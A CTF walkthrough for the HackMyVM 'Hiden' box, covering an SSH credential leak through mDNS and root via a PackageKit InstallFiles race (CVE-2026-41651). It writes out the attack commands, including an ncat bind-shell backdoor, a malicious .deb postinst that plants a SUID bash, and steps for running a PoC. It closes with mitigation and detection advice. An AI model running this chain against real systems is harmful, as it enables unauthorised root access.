---
layout: page
title: "Hiden - HackMyVM Writeup"
subtitle: "Complete walkthrough detailing reconnaissance, foothold, and privilege escalation on Linux"
permalink: /ctf/writeups/hackmyvm/hiden/
platform: hackmyvm
machine_name: "Hiden"
difficulty: Hard
os: Linux
---

## 🔍 Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ page.avatar_url | default: ('/assets/images/machines/' | append: page.machine_name | downcase | replace: ' ', '-' | replace: '_', '-' | append: '.png') | relative_url }}" alt="Hiden" class="hmv-avatar-glow" onerror="this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Hiden</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge hard">HARD</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Hard</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>
---

## 🗺 Attack Path Overview

```mermaid
graph TD
    A["Reconnaissance: Port Scan"] --> B["Foothold: mDNS credential leak - SSH as hidden"]
    B --> C["Enumeration: intentionally downgraded PackageKit 1.3.1-1"]
    C --> D["CVE-2026-41651 Pack2TheRoot: InstallFiles TOCTOU"]
    D --> E["Root .deb postinst - SUID bash in /var/tmp"]
    E --> F["Full System Compromise: root"]
```

> [!NOTE]
> This writeup details the complete attack path for the **Hiden** machine on the **HackMyVM** platform. The root stage is a real CVE chain (CVE-2026-41651 / Pack2TheRoot), not a misconfiguration.

---

## 🛰 Phase 1: Reconnaissance & Enumeration

### 1. Host Discovery & Port Scanning

```bash
nmap -sT -Pn -p- -T4 --max-rate 800 --max-retries 1 -oN full.txt 192.168.100.40
```

#### Open Ports:
- **Port 22/tcp**: SSH - OpenSSH 10.0p2 Debian 7+deb13u2
- **Port 51820/tcp**: `tcpwrapped` - custom `shell.service` running `ncat -e /bin/bash` as `hidden`

### 2. Service Enumeration

- Port 51820 only speaks after its service binds; an `ncat` listener gives a shell as `hidden`.
- mDNS/Avahi (UDP/5353) advertises a service record that leaks SSH credentials:

```
hidden : Aroipo902!
```

- `/var/log/dpkg.log.6.gz` reveals a deliberate PackageKit downgrade during image creation:

```
2026-04-30 21:31  upgrade packagekit 1.3.1-1 -> 1.3.1-1+deb13u1
2026-04-30 21:50  remove  packagekit 1.3.1-1+deb13u1
2026-04-30 21:55  install packagekit 1.3.1-1      (downgrade)
2026-04-30 22:00  install pk-payload-2219 1.0     (author test package)
```

---

## ⚡ Phase 2: Vulnerability Analysis & Foothold

### 1. Initial Shell

```bash
sshpass -p 'Aroipo902!' ssh hidden@192.168.100.40
# or: nc 192.168.100.40 51820   (ncat -e /bin/bash as hidden)
```

- No sudo rights; root SSH disabled; `su` blocks without a TTY.
- The box is Debian 13 trixie; `/tmp` is mounted `nosuid,nodev`.

#### Capturing User Flag:
```bash
cat /home/user/user.txt
# c55b38382f0e0bc741c26b1eb76e821f10352fe44b80ed99f8285f9bb174602d
```

### 2. Vulnerability Analysis

- `dpkg -l | grep packagekit` -> **packagekit 1.3.1-1**, daemon running as root.
- This version is vulnerable to **CVE-2026-41651 ("Pack2TheRoot")**, a TOCTOU in
  the `InstallFiles` D-Bus method (affected 1.0.2-1.3.4, fixed 1.3.5, Debian DSA-6226-1).
- No polkit prompt is needed: the `SIMULATE` flag (`1<<2 = 0x4`) skips authorisation,
  and three cooperating bugs let a second `InstallFiles` call overwrite the cached
  transaction state before dispatch.

---

## 🔑 Phase 3: Privilege Escalation

### 1. Local Enumeration

```bash
dpkg -l | grep -i packagekit    # 1.3.1-1 (vulnerable)
systemctl status packagekit     # running as root
journalctl -u packagekit        # transaction history
```

### 2. Pack2TheRoot - Double InstallFiles Race

Three bugs in `src/pk-transaction.c`:

| # | Bug |
|---|-----|
| 1 | `InstallFiles()` caches flags/paths unconditionally (no state guard) |
| 2 | `set_state()` silently drops the backwards `READY -> WAITING_FOR_AUTH` transition |
| 3 | `pk_transaction_run()` reads the cached flags at dispatch time, not auth time |

Attack sequence (zero interaction, ~1.1-1.4 s):

1. `InstallFiles(SIMULATE, dummy.deb)` - polkit bypassed, dispatch queued.
2. `InstallFiles(NONE, payload.deb)` - cached flags/paths overwritten before idle fires.
3. Root-owned `dpkg` installs the payload; `postinst` runs:

```sh
#!/bin/sh
install -m 4755 /bin/bash /var/tmp/.suid_bash
```

Build and run the reference PoC (patched `SUID_PATH=/var/tmp/.suid_bash`):

```bash
make
scp cve-2026-41651 hidden@192.168.100.40:/tmp/pkexploit3
# target:
chmod +x /tmp/pkexploit3 && /tmp/pkexploit3
# [+] SUCCESS - SUID bash at t+1100ms
/var/tmp/.suid_bash -p
```

Operational gotchas:

- **`/tmp` is `nosuid,nodev`** - the SUID bash must land in `/var/tmp`.
- **Same name+version `.deb` = APT no-op** - package names must be unique per run
  (the PoC PID-suffixes both files and Package fields).
- `[!] PK error 48: Failed to obtain authentication` is expected (SIMULATE bypass).
- `packagekitd` crashes **after success** with `pk-transaction.c:514 assertion
  failed: (!transaction->priv->emitted_finished)` -> `status=6/ABRT` - a forensic IOC.

#### Capturing Root Flag:
```bash
/var/tmp/.suid_bash -p -c "id; hostname; cat /root/root.txt"
# euid=0(root)
# cache
# 0b6e3aa6c5aac00bde14d9bde02e889fcec4dddd98d8c00d79cd0c2c02b65155
```

The recovered root `.bash_history` corroborates the chain: `python3 pk.py`,
`mv .suid_bash /var/tmp/`, PID-named `pk-payload-2219`, `shell.service` creation,
`adduser hidden` / `deluser user`.

---

## 🎯 Key Takeaways & Mitigation

1. **Patch PackageKit**: upgrade to 1.3.5+ (DSA-6226-1); never pin below the fixed release.
2. **Defense in depth**: monitor `journalctl -u packagekit` for the
   `pk-transaction.c:514` assertion / `status=6/ABRT` crashes and for unexpected
   `install-files` transactions from unprivileged UIDs.
3. **Mount hardening works**: `nosuid` on `/tmp` blocked the first SUID payload -
   keep it everywhere it does not break legitimate packages.
4. **Credential hygiene**: mDNS/Avahi service records must never embed secrets;
   the custom `ncat` backdoor on 51820 doubled the foothold surface.
5. **Keep software updated**: a single deliberately downgraded package turned an
   otherwise quiet low-privilege box into instant root.

---

*Writeup by: vulnquest58 | Date: 15 December 2026*
